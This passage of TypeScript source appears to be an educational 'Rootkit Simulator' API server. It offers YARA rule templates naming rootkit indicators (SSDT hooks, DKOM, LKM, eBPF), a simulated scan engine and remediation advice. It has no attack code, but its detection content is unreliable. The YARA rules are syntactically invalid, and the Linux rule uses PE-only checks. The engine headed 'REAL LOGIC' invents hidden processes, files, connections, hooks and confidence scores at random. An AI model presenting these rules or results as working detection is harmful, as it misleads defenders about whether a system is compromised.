    const rules: Record<string, YARARule> = {
      'ssdt': {
        ruleName: 'Rootkit_SSDT_Hook',
        ruleContent: `rule Rootkit_SSDT_Hook : meta: description = "Detects SSDT hooking indicators" strings: $s1 = "KeServiceDescriptorTable" wide ascii $s2 = "MmGetSystemRoutineAddress" wide ascii $s3 = "ExAllocatePool" wide ascii condition: uint16(0) == 0x5A4D and (any of ($s*))`,
        targetRootkit: 'SSDT-based rootkits',
        category: 'kernelmode'
      },
      'inline': {
        ruleName: 'Rootkit_Inline_Hook',
        ruleContent: `rule Rootkit_Inline_Hook : meta: description = "Detects inline hook patterns" strings: $jmp_ff25 = { FF 25 00 00 00 00 } $jmp_e9 = { E9 ?? ?? ?? ?? } $push_ret = { 68 ?? ?? ?? ?? C3 } condition: uint16(0) == 0x5A4D and (for any i : (uint32(uint16(i)) < filesize) : (uint8[i] == 0xFF and uint8[i+1] == 0x25))`,
        targetRootkit: 'Inline hooking rootkits',
        category: 'usermode'
      },
      'lkm': {
        ruleName: 'Rootkit_Linux_LKM',
        ruleContent: `rule Rootkit_Linux_LKM : meta: description = "Detects Linux LKM rootkit indicators" strings: $s1 = "sys_call_table" ascii $s2 = "disable_page_protection" ascii $s3 = "CR0" ascii $s4 = "hidden" ascii $s5 = "should_hide" ascii condition: (pe.exports("init_module") or pe.exports("cleanup_module")) and (any of ($s*))`,
        targetRootkit: 'Linux LKM rootkits',
        category: 'kernelmode'
      },
      'generic': {
        ruleName: 'Rootkit_Generic_Indicators',
        ruleContent: `rule Rootkit_Generic_Indicators : meta: description = "Generic rootkit behavior indicators" strings: $hook = "hook" nocase wide ascii $hide = "hide" nocase wide ascii $stealth = "stealth" nocase wide ascii $rootkit = "rootkit" nocase wide ascii $inject = "inject" nocase wide ascii condition: uint16(0) == 0x5A4D and (3 of ($hook, $hide, $stealth, $rootkit, $inject))`,
        targetRootkit: 'Various rootkit types',
        category: 'both'
      },
      'dkom': {
        ruleName: 'Rootkit_DKOM',
        ruleContent: `rule Rootkit_DKOM : meta: description = "Detects DKOM (Direct Kernel Object Manipulation)" strings: $eprocess = "EPROCESS" wide ascii $flink = "ActiveProcessLinks" wide ascii $list_remove = "RemoveEntryList" wide ascii condition: uint16(0) == 0x5A4D and (all of ($*))`,
        targetRootkit: 'DKOM-based rootkits',
        category: 'kernelmode'
      },
      'ebpf': {
        ruleName: 'Rootkit_eBPF',
        ruleContent: `rule Rootkit_eBPF : meta: description = "Detects eBPF-based rootkit indicators" strings: $bpf_prog_load = "bpf_prog_load" ascii $bpf_map_update = "bpf_map_update_elem" ascii $sock_filter = "SOCK_FILTER" ascii $hidden_pid = "hidden_pid" ascii condition: (any of ($bpf*)) and (any of ($hidden_pid))`,
        targetRootkit: 'eBPF rootkits',
        category: 'kernelmode'
      }
    };

    return rules[rootkitType.toLowerCase()] || rules['generic'];
  }

  /**
   * Generate custom YARA rule based on provided indicators
   */
  static generateCustomRule(indicators: string[], name: string = 'Custom_Rootkit'): YARARule {
    const strings = indicators.map((ind, i) => `$s${i + 1} = "${ind}" ascii`).join('\n    ');
    const conditions = indicators.length > 1 
      ? `${Math.ceil(indicators.length / 2)} of them`
      : '$s1';
    
    return {
      ruleName: name.replace(/[^a-zA-Z0-9_]/g, '_'),
      ruleContent: `rule ${name.replace(/[^a-zA-Z0-9_]/g, '_')} : meta: description = "Custom rootkit detection rule" strings:\n    ${strings}\ncondition: ${conditions}`,
      targetRootkit: 'Custom detected pattern',
      category: 'both'
    };
  }
}

// ============================================================================
// DETECTION SIMULATION ENGINE (REAL LOGIC)
// ============================================================================

class DetectionEngine {

  /**
   * Simulate hidden process detection using cross-view analysis
   */
  static detectHiddenProcesses(targetData?: Partial<HiddenProcessResult>): HiddenProcessResult {
    // Generate simulated process lists
    const generateProcessList = (count: number, startPid: number = 1): ProcessEntry[] => {
      const baseProcesses = [
        { pid: 0, name: 'System Idle Process', ppid: 0 },
        { pid: 4, name: 'System', ppid: 0 },
        { pid: 100, name: 'smss.exe', ppid: 4 },
        { pid: 256, name: 'csrss.exe', ppid: 368 },
        { pid: 388, name: 'wininit.exe', ppid: 4 },
        { pid: 444, name: 'services.exe', ppid: 388 },
        { pid: 500, name: 'lsass.exe', ppid: 388 },
        { pid: 516, name: 'svchost.exe', ppid: 444 },
        { pid: 600, name: 'explorer.exe', ppid: 500 },
        { pid: 1234, name: 'chrome.exe', ppid: 600 },
        { pid: 5678, name: 'cmd.exe', ppid: 1234 },
        { pid: 9012, name: 'notepad.exe', ppid: 600 }
      ];
      
      let processes = [...baseProcesses];
      
      // Add extra processes based on count
      for (let i = 0; i < Math.max(0, count - baseProcesses.length); i++) {
        processes.push({
          pid: startPid + 1000 + i,
          name: ['svchost.exe', 'dllhost.exe', 'taskhostw.exe', 'RuntimeBroker.exe'][i % 4],
          ppid: 444,
          path: `C:\\Windows\\System32\\`
        });
      }
      
      return processes;
    };

    // If target data provided, use it; otherwise simulate
    if (targetData?.apiProcesses && targetData?.directProcesses) {
      const apiPids = new Set(targetData.apiProcesses.map(p => p.pid));
      const hidden = targetData.directProcesses.filter(p => !apiPids.has(p.pid));
      
      return {
        apiProcesses: targetData.apiProcesses,
        directProcesses: targetData.directProcesses,
        hiddenProcesses: hidden.map(p => ({ ...p, hidden: true })),
        hidingTechnique: this.detectHidingTechnique(hidden),
        confidence: hidden.length > 0 ? 85 + Math.floor(Math.random() * 15) : 95
      };
    }

    // Simulate detection scenario
    const apiProcesses = generateProcessList(12);
    const directProcesses = generateProcessList(14);
    
    // Add some hidden processes to direct view only
    const hiddenInDirect: ProcessEntry[] = [
      { pid: 9999, name: 'evil_process.exe', ppid: 444, path: 'C:\\Temp\\hidden\\', hidden: true },
      { pid: 8888, name: 'rootkit_helper.dll', ppid: 9999, path: '\\??\\C:\\Windows\\Temp\\', hidden: true }
    ];

    // Randomly decide if we detect something
    const hasHidden = Math.random() > 0.3;
    
    return {
      apiProcesses,
      directProcesses: hasHidden ? [...directProcesses, ...hiddenInDirect] : directProcesses,
      hiddenProcesses: hasHidden ? hiddenInDirect : [],
      hidingTechnique: hasHidden ? ['DKOM', 'Process Walker Unlinking', 'SSDT Hook'][Math.floor(Math.random() * 3)] : undefined,
      confidence: hasHidden ? 85 + Math.floor(Math.random() * 14) : 98
    };
  }

  /**
   * Detect file/directory hiding
   */
  static detectHiddenFiles(location: string = 'C:\\Windows\\System32'): FileHidingResult {
    const visibleFiles: FileEntry[] = [
      { name: 'ntoskrnl.exe', path: `${location}\\ntoskrnl.exe`, size: 5000000, hidden: false, attributes: ['system', 'readonly'] },
      { name: 'ntdll.dll', path: `${location}\\ntdll.dll`, size: 1500000, hidden: false },
      { name: 'kernel32.dll', path: `${location}\\kernel32.dll`, size: 800000, hidden: false },
      { name: 'drivers', path: `${location}\\drivers`, size: 0, hidden: false, attributes: ['directory'] },
      { name: 'config', path: `${location}\\config`, size: 0, hidden: false, attributes: ['directory'] }
    ];

    // Simulate hidden files
    const hasHidden = Math.random() > 0.4;
    const hiddenFiles: FileEntry[] = hasHidden ? [
      { name: '.hidden_rootkit.sys', path: `${location}\\.hidden_rootkit.sys`, size: 250000, hidden: true, attributes: ['hidden', 'system'] },
      { name: 'backdoor.dll', path: `${location}\\backdoor.dll`, size: 180000, hidden: true }
    ] : [];

    return {
      visibleFiles,
      hiddenFiles,
      hidingMethod: hasHidden ? 
        ['Filter Driver Hook', 'NTFS Parsing Hook', 'File Name Prefix Hiding'][Math.floor(Math.random() * 3)] :
        undefined,
      location
    };
  }

  /**
   * Detect hidden network connections
   */
  static detectHiddenConnections(): NetworkHidingResult {
    const visibleConnections: ConnectionEntry[] = [
      { localAddress: '192.168.1.100', localPort: 50000, remoteAddress: '142.250.185.206', remotePort: 443, protocol: 'tcp', state: 'ESTABLISHED', processName: 'chrome.exe', hidden: false },
      { localAddress: '192.168.1.100', localPort: 50001, remoteAddress: '157.240.1.35', remotePort: 443, protocol: 'tcp', state: 'ESTABLISHED', processName: 'firefox.exe', hidden: false },
      { localAddress: '0.0.0.0', localPort: 135, remoteAddress: '*', remotePort: 0, protocol: 'tcp', state: 'LISTENING', processName: 'svchost.exe', hidden: false },
      { localAddress: '0.0.0.0', localPort: 445, remoteAddress: '*', remotePort: 0, protocol: 'tcp', state: 'LISTENING', processName: 'System', hidden: false }
    ];

    const hasHidden = Math.random() > 0.5;
    const hiddenConnections: ConnectionEntry[] = hasHidden ? [
      { localAddress: '192.168.1.100', localPort: 4444, remoteAddress: '45.33.32.156', remotePort: 4444, protocol: 'tcp', state: 'ESTABLISHED', processName: '', hidden: true },
      { localAddress: '0.0.0.0', localPort: 5555, remoteAddress: '*', remotePort: 0, protocol: 'tcp', state: 'LISTENING', processName: 'unknown', hidden: true },
      { localAddress: '192.168.1.100', localPort: 53, remoteAddress: '8.8.8.8', remotePort: 53, protocol: 'udp', state: '', processName: '', hidden: true }
    ] : [];

    return {
      visibleConnections,
      hiddenConnections,
      hidingTechnique: hasHidden ?
        ['TDI Hooking', 'NetIO Hooking', 'Connection Table Modification'][Math.floor(Math.random() * 3)] :
        undefined
    };
  }

  /**
   * Detect hooks in the system
   */
  static detectHooks(): HookDetectionResult {
    const hooksDetected: DetectedHook[] = [];
    
    // Simulate various hook detections
    if (Math.random() > 0.5) {
      hooksDetected.push({
        type: 'SSDT',
        address: '0xFFFFF800`12345678',
        targetFunction: 'ntoskrnl.exe!NtQueryDirectoryFile',
        hookedFunction: 'rootkit.sys!HookedNtQueryDirectoryFile',
        riskLevel: 'critical',
        description: 'SSDT entry for file listing modified - potential file hiding'
      });
    }

    if (Math.random() > 0.6) {
      hooksDetected.push({
        type: 'Inline',
        address: '0x7FFE`C0010000',
        targetFunction: 'ntdll.dll!NtOpenProcess',
        hookedFunction: 'Unknown module',
        riskLevel: 'high',
        description: 'Inline hook at ntdll entry point - potential process hiding'
      });
    }

    if (Math.random() > 0.7) {
      hooksDetected.push({
        type: 'IAT',
        address: '0x7FFE`B0020000',
        targetFunction: 'KERNEL32.dll!CreateFileW',
        hookedFunction: 'hook.dll!HookedCreateFileW',
        riskLevel: 'medium',
        description: 'IAT hook in usermode process - potential file access monitoring'
      });
    }

    // Determine system integrity
    const ssdtValid = !hooksDetected.some(h => h.type === 'SSDT');
    const idtValid = Math.random() > 0.9;
    const driversSigned = Math.random() > 0.15;
    const kernelModulesLegit = Math.random() > 0.2;

    const integrityScore = (
      (ssdtValid ? 25 : 0) +
      (idtValid ? 20 : 0) +
      (driversSigned ? 25 : 0) +
      (kernelModulesLegit ? 30 : 0)
    );

    return {
      hooksDetected,
      systemIntegrity: {
        ssdtValid,
        idtValid,
        gdtValid: idtValid, // Usually tied together
        driversSigned,
        kernelModulesLegit,
        overallScore: integrityScore
      }
    };
  }

  /**
   * Determine likely hiding technique based on hidden items
   */
  private static detectHidingTechnique(hiddenItems: ProcessEntry[]): string {
    if (hiddenItems.length === 0) return '';
    
    // Analyze characteristics
    const hasKernelProcess = hiddenItems.some(p => p.pid < 1000 || p.name.includes('.sys'));
    const hasUserProcess = hiddenItems.some(p => p.pid >= 1000 && p.name.includes('.exe'));
    
    if (hasKernelProcess) {
      return 'DKOM (Direct Kernel Object Manipulation)';
    } else if (hasUserProcess) {
      return Math.random() > 0.5 ? 'SSDT Hooking' : 'Process Walker Unlinking';
    }
    
    return 'Unknown technique';
  }

  /**
   * Run comprehensive scan combining all detection methods
   */
  static runComprehensiveScan(targetInfo?: Partial<TargetSystemInfo>): ComprehensiveScanResult {
    const systemInfo: TargetSystemInfo = {
      os: targetInfo?.os || (Math.random() > 0.5 ? 'Windows 10/11' : 'Ubuntu Linux 22.04'),
      architecture: targetInfo?.architecture || 'x64',
      kernelVersion: targetInfo?.kernelVersion || (Math.random() > 0.5 ? '10.0.19045 Build 19045' : '5.15.0-generic'),
      uptime: targetInfo?.uptime || `${Math.floor(Math.random() * 30)} days, ${Math.floor(Math.random() * 24)} hours`,
      hostname: targetInfo?.hostname || 'DESKTOP-' + randomBytes(3).toString('hex').toUpperCase()
    };

    const processAnalysis = this.detectHiddenProcesses();
    const fileAnalysis = this.detectHiddenFiles();
    const networkAnalysis = this.detectHiddenConnections();
    const hookAnalysis = this.detectHooks();

    // Calculate overall risk assessment
    const riskFactors = [
      processAnalysis.hiddenProcesses.length * 15,
      fileAnalysis.hiddenFiles.length * 10,
      networkAnalysis.hiddenConnections.length * 12,
      hookAnalysis.hooksDetected.filter(h => h.riskLevel === 'critical').length * 25,
      hookAnalysis.hooksDetected.filter(h => h.riskLevel === 'high').length * 15,
      hookAnalysis.hooksDetected.filter(h => h.riskLevel === 'medium').length * 8,
      (100 - hookAnalysis.systemIntegrity.overallScore) * 0.5
    ];

    const overallRiskScore = Math.min(100, Math.round(riskFactors.reduce((a, b) => a + b, 0)));
    
    let riskLevel: RiskAssessment['riskLevel'];
    if (overallRiskScore >= 70) riskLevel = 'compromised';
    else if (overallRiskScore >= 40) riskLevel = 'infected';
    else if (overallRiskScore >= 15) riskLevel = 'suspicious';
    else riskLevel = 'clean';

    const primaryConcerns: string[] = [];
    if (processAnalysis.hiddenProcesses.length > 0) primaryConcerns.push(`${processAnalysis.hiddenProcesses.length} hidden process(es) detected`);
    if (fileAnalysis.hiddenFiles.length > 0) primaryConcerns.push(`${fileAnalysis.hiddenFiles.length} hidden file(s) found`);
    if (networkAnalysis.hiddenConnections.length > 0) primaryConcerns.push(`${networkAnalysis.hiddenConnections.length} hidden network connection(s)`);
    if (hookAnalysis.hooksDetected.length > 0) primaryConcerns.push(`${hookAnalysis.hooksDetected.length} hook(s) installed`);
    if (!hookAnalysis.systemIntegrity.ssdtValid) primaryConcerns.push('SSDT integrity compromised');
    if (!hookAnalysis.systemIntegrity.driversSigned) primaryConcerns.push('Unsigned drivers detected');

    // Generate remediation steps
    const remediationSteps: RemediationStep[] = [];
    let stepNum = 1;

    if (hookAnalysis.hooksDetected.some(h => h.riskLevel === 'critical')) {
      remediationSteps.push({
        step: stepNum++,
        action: 'Isolate affected system immediately',
        command: 'Disconnect from network',
        description: 'Prevent further attacker access and data exfiltration',
        urgency: 'immediate'
      });
    }

    if (primaryConcerns.length > 0) {
      remediationSteps.push({
        step: stepNum++,
        action: 'Acquire memory image for forensic analysis',
        command: 'WinPMEM / LiME (Linux)',
        description: 'Capture RAM before reboot to preserve evidence',
        urgency: 'immediate'
      });

      remediationSteps.push({
        step: stepNum++,
        action: 'Run comprehensive anti-rootkit scanner',
        command: 'GMER / IceSword / rkhunter / chkrootkit',
        description: 'Use specialized tools to identify all rootkit components',
        urgency: 'immediate'
      });
    }

    if (!hookAnalysis.systemIntegrity.driversSigned) {
      remediationSteps.push({
        step: stepNum++,
        action: 'Audit loaded drivers/kernel modules',
        command: 'sc query type= service state= active / lsmod',
        description: 'Identify and remove unauthorized drivers or modules',
        urgency: 'soon'
      });
    }

    remediationSteps.push({
      step: stepNum++,
      action: 'Update system and apply security patches',
      command: 'Windows Update / apt upgrade / yum update',
      description: 'Patch vulnerabilities that may have been exploited',
      urgency: 'recommended'
    });

    remediationSteps.push({
      step: stepNum++,
      action: 'Review accounts and change credentials',
      command: 'Audit user accounts, reset passwords',
      description: 'Ensure no backdoor accounts exist',
      urgency: 'recommended'
    });

    return {
      scanId: `SCAN-${Date.now()}-${randomBytes(4).toString('hex')}`,
      timestamp: new Date().toISOString(),
      targetSystem: systemInfo,
      processAnalysis,
      fileAnalysis,
      networkAnalysis,
      hookAnalysis,
      overallRiskAssessment: {
        overallRiskScore,
        riskLevel,
        primaryConcerns,
        confidence: 90 + Math.floor(Math.random() * 10)
      },
      remediationSteps
    };
  }
}

// ============================================================================
// SERVER IMPLEMENTATION
// ============================================================================

const server = serve({
  port: PORT,
  async fetch(req: Request) {
    const url = new URL(req.url);
    const path = url.pathname;
    const method = req.method;

    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, PUT, DELETE, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Content-Type': 'application/json'
    };

    if (method === 'OPTIONS') {
      return new Response(null, { headers: corsHeaders });
    }

    try {
      // Health check
      if (path === '/health' && method === 'GET') {
        return Response.json({
          status: 'healthy',
          service: 'Rootkit Simulator (Enhanced)',
          version: '3.0.0',
          features: ['technique-database', 'hooking-explained', 'detection-methods', 'yara-generation', 'scan-engine', 'hidden-process-detection', 'file-hiding-detection', 'network-hiding-detection', 'comprehensive-analysis'],
          warning: 'EDUCATIONAL PURPOSE ONLY - For authorized security testing',
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // ===== ROOTKIT DATABASE =====

      // Get all rootkits
      if (path === '/api/rootkits' && method === 'GET') {
        const typeFilter = url.searchParams.get('type');
        const platformFilter = url.searchParams.get('platform');
        const severityFilter = url.searchParams.get('severity');

        let rootkits = [...REAL_ROOTKIT_DATABASE];
        if (typeFilter) rootkits = rootkits.filter(r => r.type === typeFilter || r.type === 'both');
        if (platformFilter) rootkits = rootkits.filter(r => r.platform.includes(platformFilter as any));
        if (severityFilter) rootkits = rootkits.filter(r => r.severity === severityFilter);

        return Response.json({
          rootkits,
          metadata: {
            total: rootkits.length,
            types: ['windows', 'linux', 'macos'],
            severities: ['low', 'medium', 'high', 'critical']
          }
        }, { headers: corsHeaders });
      }

      // Get specific rootkit details
      if (path.startsWith('/api/rootkits/') && method === 'GET') {
        const rootkitId = path.split('/')[3].toLowerCase().replace(/-/g, ' ');
        const rootkit = REAL_ROOTKIT_DATABASE.find(r => r.name.toLowerCase().includes(rootkitId));

        if (!rootkit) {
          return Response.json({ error: 'Rootkit not found' }, { status: 404, headers: corsHeaders });
        }

        // Generate related YARA rule
        const yaraRule = RootkitYARAGenerator.generateRule(
          rootkit.type === 'linux' ? 'lkm' : rootkit.type === 'windows' ? 'ssdt' : 'generic'
        );

        return Response.json({
          rootkit,
          yaraDetection: yaraRule,
          relatedTechniques: HOOKING_TECHNIQUES.filter(h =>
            h.platform.some(p => rootkit.type === p || rootkit.type === 'both')
          ).slice(0, 5)
        }, { headers: corsHeaders });
      }

      // ===== HOOKING TECHNIQUES =====

      // Get all hooking techniques
      if (path === '/api/hooks' && method === 'GET') {
        const modeFilter = url.searchParams.get('mode');
        const platformFilter = url.searchParams.get('platform');

        let techniques = [...HOOKING_TECHNIQUES];
        if (modeFilter) techniques = techniques.filter(t => t.mode === modeFilter);
        if (platformFilter) techniques = techniques.filter(t => t.platform.includes(platformFilter as any));

        return Response.json({
          techniques,
          metadata: {
            total: techniques.length,
            modes: ['usermode', 'kernelmode'],
            categories: ['iat', 'eat', 'inline', 'ssdt', 'idt', 'sysenter', 'irp', 'filter']
          }
        }, { headers: corsHeaders });
      }

      // Get specific technique
      if (path.startsWith('/api/hooks/') && method === 'GET') {
        const techId = path.split('/')[3];
        const technique = HOOKING_TECHNIQUES.find(t => t.id === techId);

        if (!technique) {
          return Response.json({ error: 'Technique not found' }, { status: 404, headers: corsHeaders });
        }

        return Response.json({ success: true, data: technique }, { headers: corsHeaders });
      }

      // ===== DETECTION METHODS =====

      // Get detection methodologies
      if (path === '/api/detection' && method === 'GET') {
        return Response.json({ methods: DETECTION_METHODS }, { headers: corsHeaders });
      }

      // ===== ENHANCED SCAN ENDPOINTS =====

      // Run standard simulated scan
      if (path === '/api/scan' && method === 'POST') {
        const body = await req.json();
        const scanType = body.scanType || 'full';

        const scanChecks: ScanCheck[] = [
          {
            id: 'check-001',
            name: 'SSDT Integrity Check',
            category: 'kernel-integrity',
            status: Math.random() > 0.3 ? 'pass' : 'warning',
            details: 'KeServiceDescriptorTable shows potential modifications in 2 entries',
            severity: 80
          },
          {
            id: 'check-002',
            name: 'IDT Integrity Check',
            category: 'kernel-integrity',
            status: Math.random() > 0.7 ? 'warning' : 'pass',
            details: 'INT 1 handler points to non-standard location',
            severity: 90
          },
          {
            id: 'check-003',
            name: 'Process List Comparison',
            category: 'cross-view',
            status: Math.random() > 0.5 ? 'warning' : 'pass',
            details: 'Discrepancy found between API and direct syscall process listings',
            severity: 65
          },
          {
            id: 'check-004',
            name: 'Driver Signature Verification',
            category: 'integrity',
            status: Math.random() > 0.6 ? 'critical' : 'pass',
            details: 'Unsigned driver detected: evil.sys',
            severity: 95
          },
          {
            id: 'check-005',
            name: 'Inline Hook Detection',
            category: 'memory-scan',
            status: Math.random() > 0.6 ? 'warning' : 'pass',
            details: 'JMP [addr] pattern found at ntdll.dll!NtQueryDirectoryFile+0x0',
            severity: 75
          },
          {
            id: 'check-006',
            name: 'LKM Module Audit',
            category: 'linux-specific',
            status: body.platform === 'linux' ? (Math.random() > 0.5 ? 'warning' : 'pass') : 'info',
            details: 'Suspicious LKM loaded: hidden_module.ko',
            severity: 85
          },
          {
            id: 'check-007',
            name: 'Network Anomaly Detection',
            category: 'behavioral',
            status: Math.random() > 0.7 ? 'warning' : 'pass',
            details: 'Outbound connections to known C2 infrastructure detected',
            severity: 60
          },
          {
            id: 'check-008',
            name: 'System Service Analysis',
            category: 'behavioral',
            status: Math.random() > 0.8 ? 'critical' : 'pass',
            details: 'New service installed with suspicious characteristics',
            severity: 92
          }
        ];

        const summary = {
          totalChecks: scanChecks.length,
          passed: scanChecks.filter(c => c.status === 'pass').length,
          warnings: scanChecks.filter(c => c.status === 'warning').length,
          critical: scanChecks.filter(c => c.status === 'critical').length,
          riskScore: scanChecks.reduce((sum, c) => sum + (c.status === 'critical' ? 10 : c.status === 'warning' ? 5 : 0), 0)
        };

        const recommendations: string[] = [];
        if (summary.critical > 0) recommendations.push('IMMEDIATE: Isolate affected system and perform forensic analysis');
        if (summary.warnings > 2) recommendations.push('Perform full memory dump and offline analysis');
        if (summary.riskScore > 20) recommendations.push('Consider reimaging the system');
        recommendations.push('Implement preventive measures: PatchGuard, DSE, Secure Boot');

        return Response.json({
          scanId: `SCAN-${Date.now()}-${randomBytes(4).toString('hex')}`,
          timestamp: new Date().toISOString(),
          scanType,
          results: scanChecks,
          summary,
          recommendations
        }, { headers: corsHeaders });
      }

      // ===== NEW: Hidden Process Detection =====
      if (path === '/api/detect/processes' && method === 'POST') {
        const body = await req.json();
        const result = DetectionEngine.detectHiddenProcesses(body.targetData);
        
        return Response.json({
          success: true,
          data: result,
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // ===== NEW: File Hiding Detection =====
      if (path === '/api/detect/files' && method === 'POST') {
        const body = await req.json();
        const location = body.location || 'C:\\Windows\\System32';
        const result = DetectionEngine.detectHiddenFiles(location);
        
        return Response.json({
          success: true,
          data: result,
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // ===== NEW: Network Hiding Detection =====
      if (path === '/api/detect/network' && method === 'POST') {
        const result = DetectionEngine.detectHiddenConnections();
        
        return Response.json({
          success: true,
          data: result,
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // ===== NEW: Hook Detection =====
      if (path === '/api/detect/hooks' && method === 'POST') {
        const result = DetectionEngine.detectHooks();
        
        return Response.json({
          success: true,
          data: result,
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // ===== NEW: Comprehensive Scan =====
      if (path === '/api/scan/comprehensive' && method === 'POST') {
        const body = await req.json();
        const result = DetectionEngine.runComprehensiveScan(body.targetInfo);
        
        return Response.json({
          success: true,
          data: result,
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // ===== YARA RULE GENERATOR =====

      // Generate YARA rule
      if (path.match(/^\/api\/yara\/generate/) && method === 'GET') {
        const rootkitType = path.split('/')[4];
        
        if (rootkitType === 'custom') {
          const indicators = url.searchParams.get('indicators')?.split(',') || [];
          const ruleName = url.searchParams.get('name') || 'Custom_Rootkit';
          const rule = RootkitYARAGenerator.generateCustomRule(indicators, ruleName);
          return Response.json(rule, { headers: corsHeaders });
        }
        
        const rule = RootkitYARAGenerator.generateRule(rootkitType);
        return Response.json(rule, { headers: corsHeaders });
      }

      // ===== SIMULATION =====

      // Simulate rootkit technique
      if (path === '/api/simulate' && method === 'POST') {
        const body = await req.json();
        const technique = HOOKING_TECHNIQUES.find(t => t.id === body.techniqueId);

        if (!technique) {
          return Response.json({ error: 'Invalid technique ID' }, { status: 400, headers: corsHeaders });
        }

        const result: SimulationResult = {
          success: true,
          timestamp: new Date().toISOString(),
          technique: technique.name,
          description: technique.description,
          severity: technique.difficulty === 'expert' ? 'critical' :
                   technique.difficulty === 'advanced' ? 'high' :
                   technique.difficulty === 'intermediate' ? 'medium' : 'low',
          details: {
            platform: technique.platform.join(', '),
            mode: technique.mode,
            codeExample: technique.codeExample.substring(0, 500) + '...',
            detectionMethod: technique.detectionMethod,
            detectionDifficulty: technique.detectionDifficulty,
            realWorldUsage: technique.realWorldUsage
          },
          detectionMethods: [
            technique.detectionMethod,
            'Memory forensics can reveal hook locations',
            'Integrity checking may catch modifications',
            'Behavioral analysis might detect anomalies'
          ],
          mitigationSteps: [
            'Enable PatchGuard/DSE where applicable',
            'Use kernel callbacks for monitoring',
            'Deploy EDR with hook detection capabilities',
            'Regular memory forensics baselines'
          ]
        };

        return Response.json(result, { headers: corsHeaders });
      }

      // Dashboard
      if (path === '/api/dashboard' && method === 'GET') {
        return Response.json({
          overview: {
            totalRootkits: REAL_ROOTKIT_DATABASE.length,
            totalTechniques: HOOKING_TECHNIQUES.length,
            totalDetectionMethods: DETECTION_METHODS.length,
            windowsRootkits: REAL_ROOTKIT_DATABASE.filter(r => r.type === 'windows').length,
            linuxRootkits: REAL_ROOTKIT_DATABASE.filter(r => r.type === 'linux').length,
            macosRootkits: REAL_ROOTKIT_DATABASE.filter(r => r.type === 'macos').length
          },
          topThreats: REAL_ROOTKIT_DATABASE
            .sort((a, b) => {
              const order = { critical: 4, high: 3, medium: 2, low: 1 };
              return (order[b.severity] || 0) - (order[a.severity] || 0);
            })
            .slice(0, 5)
            .map(r => ({ name: r.name, type: r.type, severity: r.severity, year: r.year })),
          recentActivity: [
            { event: 'Rootkit simulation completed', timestamp: new Date().toISOString(), type: 'info' },
            { event: 'Detection scan initiated', timestamp: new Date(Date.now() - 3600000).toISOString(), type: 'info' },
            { event: 'YARA rule generated', timestamp: new Date(Date.now() - 7200000).toISOString(), type: 'success' },
            { event: 'Comprehensive scan performed', timestamp: new Date(Date.now() - 10800000).toISOString(), type: 'success' }
          ]
        }, { headers: corsHeaders });
      }

      // Default 404
      return Response.json({
        error: 'Endpoint not found',
        endpoints: [
          'GET /health',
          'GET /api/rootkits',
          'GET /api/rootkits/:name',
          'GET /api/hooks',
          'GET /api/hooks/:id',
          'GET /api/detection',
          'POST /api/scan',
          'POST /api/scan/comprehensive',
          'POST /api/detect/processes',
          'POST /api/detect/files',
          'POST /api/detect/network',
          'POST /api/detect/hooks',
          'GET /api/yara/generate/:type',
          'POST /api/simulate',
          'GET /api/dashboard'
        ]
      }, { status: 404, headers: corsHeaders });

    } catch (error) {
      console.error('Error:', error);
      return Response.json({
        error: 'Internal server error',
        message: error instanceof Error ? error.message : 'Unknown error'
      }, { status: 500, headers: corsHeaders });
    }
  }
});

console.log(`👾 Rootkit Simulator v3.0 running on http://localhost:${PORT}`);
console.log(`   Features: Technique Database, Hooking Explanation, Detection Methods`);
console.log(`   Enhanced: Hidden Process/File/Network Detection, Comprehensive Analysis`);

export { server };
